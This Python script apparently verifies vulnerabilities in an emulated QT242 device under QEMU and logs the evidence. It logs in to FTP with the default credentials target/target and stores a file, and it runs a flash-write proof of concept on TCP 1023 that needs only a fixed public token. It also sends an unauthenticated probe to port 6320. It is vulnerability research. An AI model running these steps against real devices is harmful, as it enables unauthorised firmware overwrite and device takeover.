"""Host-side probes for the emulated QT242 (loopback only, QEMU user net with restrict=on).

Based on forward.py from emulation_evidence (HTTP GET /), extended with:
  * hostfwd for guest 21 (FTP) and 1023 (online update service) in addition to 80
  * FTP default-credential login (control channel, plus STOR if the server offers PASV)
  * the TCP 1023 update-service PoC: fixed public token + arbitrary bytes -> raw flash write
Everything is logged verbatim to files under the run directory.
"""
import os, sys, socket, subprocess as sp, shlex, time, re

GUEST = '192.168.1.101'


def attach(args, out):
    ports = {}
    for g in (80, 21, 1023, 6320):
        with socket.socket() as sock:
            sock.bind(('127.0.0.1', 0))
            ports[g] = sock.getsockname()[1]
    p = args.index('-nic')
    fwd = ','.join(f'hostfwd=tcp:127.0.0.1:{ports[g]}-{GUEST}:{g}' for g in (80, 21, 1023, 6320))
    args[p:p+2] = ['-netdev', f'user,id=local,restrict=on,ipv6=off,net=192.168.1.0/24,host=192.168.1.2,{fwd}',
                   '-object', f'filter-dump,id=frames,netdev=local,file={out}/emac.pcap']
    (out/'host_port').write_text(str(ports[80])+'\n')
    (out/'host_ports.txt').write_text(''.join(f'guest {g} -> 127.0.0.1:{ports[g]}\n' for g in (80, 21, 1023, 6320)))
    return ports


def show(b):
    return repr(b)[2:-1]


def drain(sock, quiet=0.6, total=6.0):
    """Read until `quiet` seconds pass without data (or `total` seconds, or EOF)."""
    sock.settimeout(quiet)
    buf = b''
    t0 = time.time()
    while time.time()-t0 < total:
        try:
            d = sock.recv(4096)
        except socket.timeout:
            break
        except OSError:
            break
        if not d:
            buf += b'<EOF>'
            break
        buf += d
    return buf


def wait_for(sock, needle, total=10.0):
    sock.settimeout(0.5)
    buf = b''
    t0 = time.time()
    while needle not in buf and time.time()-t0 < total:
        try:
            d = sock.recv(4096)
        except socket.timeout:
            continue
        if not d:
            buf += b'<EOF>'
            break
        buf += d
    return buf


class Log:
    def __init__(self, path):
        self.f = open(path, 'wb')
    def __call__(self, s):
        if isinstance(s, bytes):
            s = repr(s)[2:-1]
        line = f'[{time.strftime("%H:%M:%S")}] {s}\n'
        self.f.write(line.encode()); self.f.flush()
    def close(self):
        self.f.close()


def http(port, out):
    curl = ['curl', '-q', '--noproxy', '*', '-iv', '--raw', '--http1.1', '--connect-timeout', '3', '--max-time', '7',
            '-H', 'Host: 192.168.1.101', '-H', 'Connection: close', f'http://127.0.0.1:{port}/']
    (out/'curl.sh').write_text(shlex.join(curl)+'\n')
    with (out/'probes.txt').open('wb') as f:
        rc = sp.run(curl, stdout=f, stderr=sp.STDOUT).returncode
    (out/'curl.exit').write_text(str(rc)+'\n')


def rline(sock, total):
    """Read until a CRLF-terminated reply arrives or `total` seconds pass."""
    sock.settimeout(0.5)
    buf = b''
    t0 = time.time()
    while time.time() - t0 < total:
        try:
            d = sock.recv(4096)
        except socket.timeout:
            if buf.endswith(b'\r\n'):
                break
            continue
        except OSError:
            break
        if not d:
            buf += b'<EOF>'
            break
        buf += d
    return buf


def ftp(port, out, monitor):
    L = Log(out/'ftp.txt')
    L(f'connect 127.0.0.1:{port} -> guest 192.168.1.101:21')
    s = socket.create_connection(('127.0.0.1', port), timeout=5)
    L('<< ' + show(rline(s, 6.0)))

    def cmd(c, total=8.0):
        L('>> ' + c)
        s.sendall(c.encode()+b'\r\n')
        r = rline(s, total)
        L('<< ' + show(r) + ('   [no reply in %.0f s]' % total if not r.strip() else ''))
        return r

    # negative control: a non-default account
    cmd('USER root')
    r = cmd('PASS root')
    L('NEGATIVE CONTROL root/root: ' + ('REJECTED' if not r.startswith(b'230') else 'ACCEPTED'))
    # vendor default account (printed in the shipped manual)
    cmd('USER target')
    r = cmd('PASS target')
    L('DEFAULT target/target: ' + ('LOGIN OK' if r.startswith(b'230') else 'LOGIN FAILED'))
    r = cmd('CWD /tffs0', total=30.0)
    if not r.strip():
        L('no reply to the first post-login command within 30 s; write test skipped')
    else:
        cmd('PWD')
        cmd('TYPE I')
        r = cmd('PASV')
        m = re.search(rb'\((\d+),(\d+),(\d+),(\d+),(\d+),(\d+)\)', r)
        if r.startswith(b'227') and m:
            gport = int(m.group(5))*256+int(m.group(6))
            with socket.socket() as t:
                t.bind(('127.0.0.1', 0)); hport = t.getsockname()[1]
            res = monitor(f'hostfwd_add tcp:127.0.0.1:{hport}-:{gport}')
            L(f'hostfwd_add tcp:127.0.0.1:{hport}-:{gport} -> {res.strip()}')
            data = b'B04-20 PoC: stored via FTP with default credentials\n'
            d = socket.create_connection(('127.0.0.1', hport), timeout=5)
            r1 = cmd('STOR poc_b04_20.txt', total=10.0)
            d.sendall(data)
            d.close()
            r2 = drain(s, quiet=1.0)
            L('<< ' + show(r2))
            L(f'STOR result: {r1!r} {r2!r}; {len(data)} bytes offered')
            with socket.socket() as t:
                t.bind(('127.0.0.1', 0)); hport2 = t.getsockname()[1]
            r = cmd('PASV')
            m = re.search(rb'\((\d+),(\d+),(\d+),(\d+),(\d+),(\d+)\)', r)
            if r.startswith(b'227') and m:
                gport = int(m.group(5))*256+int(m.group(6))
                monitor(f'hostfwd_add tcp:127.0.0.1:{hport2}-:{gport}')
                d = socket.create_connection(('127.0.0.1', hport2), timeout=5)
                cmd('RETR /tffs0/poc_b04_20.txt', total=10.0)
                got = drain(d, quiet=1.0)
                d.close()
                L('<< data: ' + show(got))
                L('<< ' + show(drain(s, quiet=1.0)))
        else:
            L('PASV not offered; write test limited to CWD /tffs0 (control channel)')
    cmd('QUIT', total=5.0)
    s.close()
    L.close()


def tcp6320(port, out):
    L = Log(out/'tcp6320.txt')
    s = socket.create_connection(('127.0.0.1', port), timeout=5)
    L('connect 127.0.0.1:%d -> guest 192.168.1.101:6320' % port)
    L(">> 4 raw bytes: 00 00 00 00 (first 4 bytes = command word 0; no authentication)")
    s.sendall(b'\x00\x00\x00\x00')
    r = drain(s, quiet=2.0, total=6.0)
    L('<< ' + show(r))
    s.close()
    L('6320 probe sent; see usart0.log for the service console output')
    L.close()


TOKEN_HDR = b'Updata dm642 rom, device : IPQAM3.0, filesize = %d.'
PAYLOAD = (b'QT242-PoC-2026 ' * 8)[:64]


def tcp1023(port, out):
    script = os.getenv('POC_SCRIPT')          # run the published PoC script instead of the built-in probe
    if script:
        L = Log(out/'tcp1023_script.txt')
        for extra in ([], ['--execute']):
            cmd = [sys.executable, script, '127.0.0.1', str(port)] + extra
            L('$ python3 ' + ' '.join(cmd[2:]))
            r = sp.run(cmd, capture_output=True, text=True, timeout=90)
            L(r.stdout.rstrip()); L('exit code %d' % r.returncode)
            if r.stderr.strip():
                L('stderr: ' + r.stderr.strip())
            time.sleep(1.5)
        L.close(); return
    L = Log(out/'tcp1023.txt')
    # negative control: the public token changed -> sscanf fails -> "File size error!"
    s = socket.create_connection(('127.0.0.1', port), timeout=5)
    L('connect 127.0.0.1:%d -> guest 192.168.1.101:1023' % port)
    wrong = b'Updata dm642 rom, device : IPQAM9.9, filesize = 64.'
    L('>> ' + show(wrong))
    s.sendall(wrong)
    r = drain(s, quiet=1.0)
    L('<< ' + show(r))
    L('NEGATIVE CONTROL wrong token: ' + ('REJECTED' if b'File size error' in r else 'NOT REJECTED'))
    s.close()
    time.sleep(1.5)            # service closes, taskDelay(1000), accept() again
    # PoC: the fixed token is the only check
    s = socket.create_connection(('127.0.0.1', port), timeout=5)
    hdr = (TOKEN_HDR % len(PAYLOAD))
    L('connect 127.0.0.1:%d -> guest 192.168.1.101:1023' % port)
    L('>> ' + show(hdr))
    s.sendall(hdr)
    r1 = wait_for(s, b'Start receive data!')
    L('<< ' + show(r1))
    L('>> %d raw bytes: %r' % (len(PAYLOAD), PAYLOAD))
    s.sendall(PAYLOAD)
    r2 = drain(s, quiet=3.0, total=20.0)
    L('<< ' + show(r2))
    s.close()
    L('POC: ' + ('FLASH WRITTEN + REBOOT ANNOUNCED' if b'Updata done' in r2 else 'NOT COMPLETED'))
    L.close()


def probe(ports, proc, out, monitor):
    ss = sp.run(['ss', '-H', '-lntup'], stdout=sp.PIPE, text=True, check=True)
    rows = [s for s in ss.stdout.splitlines(True) if f'pid={proc.pid},' in s]
    (out/'netstat.txt').write_text(''.join(rows))
    if not any(f'127.0.0.1:{ports[80]} ' in s for s in rows):
        raise ValueError('loopback forward not owned by this QEMU')
    http(ports[80], out)
    for name, fn in (('ftp', lambda: ftp(ports[21], out, monitor)), ('tcp6320', lambda: tcp6320(ports[6320], out)), ('tcp1023', lambda: tcp1023(ports[1023], out))):
        try:
            fn()
        except Exception as exc:          # keep going: one probe must not hide the others
            (out/(name + '_error.txt')).write_text(repr(exc)+'\n')
